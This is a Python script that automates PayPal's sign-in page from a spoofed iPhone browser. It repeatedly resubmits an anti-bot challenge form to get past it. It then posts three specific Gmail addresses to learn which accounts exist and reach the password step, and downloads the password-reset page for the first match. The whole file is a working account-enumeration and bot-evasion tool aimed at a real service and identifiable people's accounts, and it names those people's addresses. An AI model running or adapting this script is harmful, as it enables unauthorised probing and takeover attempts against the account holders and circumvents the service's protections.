import re,http.cookiejar,urllib.request,urllib.parse,time,sys
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1'
cj=http.cookiejar.CookieJar()
op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
H={'User-Agent':UA,'Accept':'text/html,application/xhtml+xml','Accept-Language':'en-US,en;q=0.9','Accept-Encoding':'identity'}
def req(url,data=None,extra=None):
    hh=dict(H)
    if extra: hh.update(extra)
    r=urllib.request.Request(url,data=data,headers=hh,method='POST' if data is not None else 'GET')
    try:
        with op.open(r,timeout=40) as f: return f.status,f.read().decode('utf-8','replace'),f.url
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace'),url
    except Exception as e: return 0,repr(e),url
def inputs(b):
    d={}
    for m in re.finditer(r'<input[^>]*>',b):
        a=dict(re.findall(r'([\w-]+)="([^"]*)"',m.group(0)))
        if a.get('name'): d[a['name']]=a.get('value','')
    return d
def solve(form):
    for i in range(8):
        f=dict(form)
        st,b,u=req('https://www.paypal.com/signin?adsddcaptcha=1&YWRzZGRjYXB0Y2hh=1',urllib.parse.urlencode(f).encode(),{'Content-Type':'application/x-www-form-urlencoded','Referer':'https://www.paypal.com/signin'})
        print('DDPOST',i,st,len(b),'login_email' in b,flush=True)
        if st==200 and 'login_email' in b: return b
        nf=inputs(b)
        if 'adsddtoken' not in nf: print('  noname',list(nf)[:8],flush=True); return None
        form=nf
    return None
st,b,u=req('https://www.paypal.com/signin?country.x=US&locale.x=en_US')
print('GET',st,len(b),'login_email' in b,flush=True)
if st==200 and 'login_email' in b: lb=b
else:
    f=inputs(b)
    if 'adsddtoken' not in f: print('NOADS'); sys.exit()
    lb=solve(f)
if not lb: print('DD_FAIL'); sys.exit()
m=re.search(r'<form[^>]*action="([^"]+)"',lb); act=m.group(1) if m else '/signin'
print('ACTION',act,flush=True)
base=inputs(lb)
for email in ['sharpstudentdocuments@gmail.com','jripperpadre@gmail.com','examsguide3@gmail.com']:
    f=dict(base); f.pop('login_password',None); f['login_email']=email
    st2,b2,u2=req('https://www.paypal.com'+act if act.startswith('/') else act,urllib.parse.urlencode(f).encode(),{'Content-Type':'application/x-www-form-urlencoded','Referer':'https://www.paypal.com/signin'})
    low=b2.lower()
    print('EMAIL',email,st2,len(b2),'PW' if 'login_password' in b2 else 'nameonly','HCAP' if 'hcaptcha' in low else '','TROUBLE' if 'having trouble' in low else '',flush=True)
    if 'login_password' in b2:
        links=re.findall(r'href="([^"]*(?:forgot|trouble|reset)[^"]*)"',b2,flags=re.I)
        print('  LINKS',links[:5],flush=True)
        open('pwpage.html','w').write(b2)
        for l in links[:1]:
            ll=l.replace('&amp;','&'); u3='https://www.paypal.com'+ll if ll.startswith('/') else ll
            s3,b3,u4=req(u3); print(' FORGOT',s3,len(b3),flush=True); open('forgot.html','w').write(b3)
        break
print('DONE')
